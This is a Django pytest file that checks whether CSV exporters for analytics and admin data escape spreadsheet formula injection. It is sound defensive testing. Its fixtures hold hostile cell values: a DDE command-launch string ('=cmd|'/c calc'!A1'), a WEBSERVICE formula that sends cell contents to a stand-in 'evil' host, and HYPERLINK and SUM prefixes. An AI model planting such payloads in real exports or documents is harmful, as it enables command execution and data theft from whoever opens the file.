"""CSV formula injection in the analytics exporters.

Untrusted input (request text, author name/department) is written to CSV
that gets opened in Excel (BOM + utf-8-sig). A cell starting with
`= + - @` executes as a formula. csv_safe escapes it with a leading apostrophe."""

import csv
import io
from pathlib import Path

import pytest
from django.core.management import call_command

from core.admin import export_requests_csv
from core.models import DutyCalendar, IntakePath, Request, RequestStatus, Team, Zone
from core.services.slack_text import csv_safe

pytestmark = pytest.mark.django_db


def test_csv_safe_neutralizes_formula_prefixes():
    for danger in ("=WEBSERVICE(0)", "+1", "-1", "@SUM(1)", "\tX", "\rX"):
        assert csv_safe(danger).startswith("'"), danger
    # Plain text and non-leading special characters are left untouched.
    assert csv_safe("обычный текст") == "обычный текст"
    assert csv_safe("платформа=iOS") == "платформа=iOS"  # `=` not at the start
    assert csv_safe(None) == ""


def _malicious_request():
    team = Team.objects.create(trigger="qa", internal_channel_id="C_INT", created_by="t")
    req = Request.objects.create(
        team=team,
        source_channel_id="C_SRC",
        source_root_ts="1.1",
        source_invocation_ts="1.1",
        author_user_id="U1",
        author_name="=cmd|'/c calc'!A1",
        author_department="+HYPERLINK(0)",
        question_text='=WEBSERVICE("http://evil/"&A1)',
        status=RequestStatus.OPEN,
    )
    return req


def _decode(content: bytes) -> list[list[str]]:
    return list(csv.reader(io.StringIO(content.decode("utf-8-sig")), delimiter=";"))


def _workspace_csv_path(name: str) -> Path:
    path = Path.cwd() / name
    path.unlink(missing_ok=True)
    return path


def test_export_requests_csv_neutralizes_injection():
    _malicious_request()
    resp = export_requests_csv(None, None, Request.objects.all())
    rows = _decode(resp.content)
    header, data = rows[0], rows[1]
    cell = dict(zip(header, data))
    # Every untrusted cell is neutralized with a leading apostrophe.
    assert cell["author_name"].startswith("'=cmd")
    assert cell["author_department"].startswith("'+HYPERLINK")
    assert cell["question_text"].startswith("'=WEBSERVICE")


def test_export_analytics_command_neutralizes_injection():
    _malicious_request()
    out = _workspace_csv_path("analytics-export-test.csv")
    try:
        call_command("export_analytics", "--out", str(out))
        rows = _decode(out.read_bytes())
    finally:
        out.unlink(missing_ok=True)
    cell = dict(zip(rows[0], rows[1]))
    assert cell["author_name"].startswith("'=cmd")
    assert cell["author_department"].startswith("'+HYPERLINK")
    assert cell["question_text"].startswith("'=WEBSERVICE")


def test_export_requests_csv_neutralizes_injection_in_zone_and_calendar_names():
    """Zone.name/DutyCalendar.name are also admin-editable free text (team
    admin, not superuser), but used to not go through csv_safe unlike
    author_name/question_text — same hole, just a different field."""
    team = Team.objects.create(trigger="qa3", internal_channel_id="C_INT3", created_by="t")
    zone = Zone.objects.create(team=team, name="=cmd|'/c calc'!A1")
    calendar = DutyCalendar.objects.create(
        team=team, name="+HYPERLINK(0)", calendar_id="c@group.calendar.google.com"
    )
    Request.objects.create(
        team=team,
        zone=zone,
        routed_calendar=calendar,
        source_channel_id="C_SRC3",
        source_root_ts="3.3",
        source_invocation_ts="3.3",
        author_user_id="U3",
        question_text="текст",
        status=RequestStatus.OPEN,
    )

    resp = export_requests_csv(None, None, Request.objects.all())
    rows = _decode(resp.content)
    cell = dict(zip(rows[0], rows[1]))
    assert cell["route_label"].startswith("'=cmd")
    assert cell["routed_calendar"].startswith("'+HYPERLINK")


def test_export_analytics_command_neutralizes_injection_in_zone_and_trigger():
    team = Team.objects.create(trigger="=cmd", internal_channel_id="C_INT4", created_by="t")
    zone = Zone.objects.create(team=team, name="@SUM(1)")
    Request.objects.create(
        team=team,
        zone=zone,
        source_channel_id="C_SRC4",
        source_root_ts="4.4",
        source_invocation_ts="4.4",
        author_user_id="U4",
        question_text="текст",
        status=RequestStatus.OPEN,
    )

    out = _workspace_csv_path("analytics-zone-injection-test.csv")
    try:
        call_command("export_analytics", "--out", str(out))
        rows = _decode(out.read_bytes())
    finally:
        out.unlink(missing_ok=True)
    cell = dict(zip(rows[0], rows[1]))
    assert cell["team"].startswith("'=cmd")
    assert cell["zone"].startswith("'@SUM")


def test_exports_fall_back_to_request_type_when_zone_is_empty():
    team = Team.objects.create(trigger="qa2", internal_channel_id="C_INT2", created_by="t")
    path = IntakePath.objects.create(team=team, name="Подборка ссылок")
    Request.objects.create(
        team=team,
        intake_path=path,
        source_channel_id="C_SRC",
        source_root_ts="2.2",
        source_invocation_ts="2.2",
        author_user_id="U2",
        question_text="текст",
        status=RequestStatus.OPEN,
    )

    admin_rows = _decode(export_requests_csv(None, None, Request.objects.all()).content)
    assert dict(zip(admin_rows[0], admin_rows[1]))["route_label"] == "Подборка ссылок"

    out = _workspace_csv_path("analytics-route-test.csv")
    try:
        call_command("export_analytics", "--out", str(out))
        cmd_rows = _decode(out.read_bytes())
    finally:
        out.unlink(missing_ok=True)
    assert dict(zip(cmd_rows[0], cmd_rows[1]))["zone"] == "Подборка ссылок"
